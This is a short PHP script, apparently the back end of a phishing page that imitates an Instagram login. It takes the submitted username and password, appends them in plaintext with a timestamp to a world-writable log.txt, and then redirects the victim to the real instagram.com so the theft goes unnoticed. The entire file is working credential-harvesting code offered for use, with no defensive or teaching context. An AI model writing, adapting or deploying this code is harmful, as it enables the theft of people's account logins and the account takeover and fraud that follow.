<?php
ob_start(); // Start output buffering to prevent header issues

$logFile = 'log.txt';

// Auto-create log.txt if it doesn't exist
if (!file_exists($logFile)) {
    file_put_contents($logFile, '');
    chmod($logFile, 0666);
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $username = trim($_POST['username'] ?? '');
    $password = trim($_POST['password'] ?? '');

    // Append credentials to log.txt
    $entry = "Username: $username | Password: $password | Time: " . date("Y-m-d H:i:s") . "\n";
    file_put_contents($logFile, $entry, FILE_APPEND | LOCK_EX);

    // Redirect to Instagram
    header("Location: https://www.instagram.com/");
    exit;
} else {
    header("Location: index.php");
    exit;
}

// End output buffering
ob_end_flush();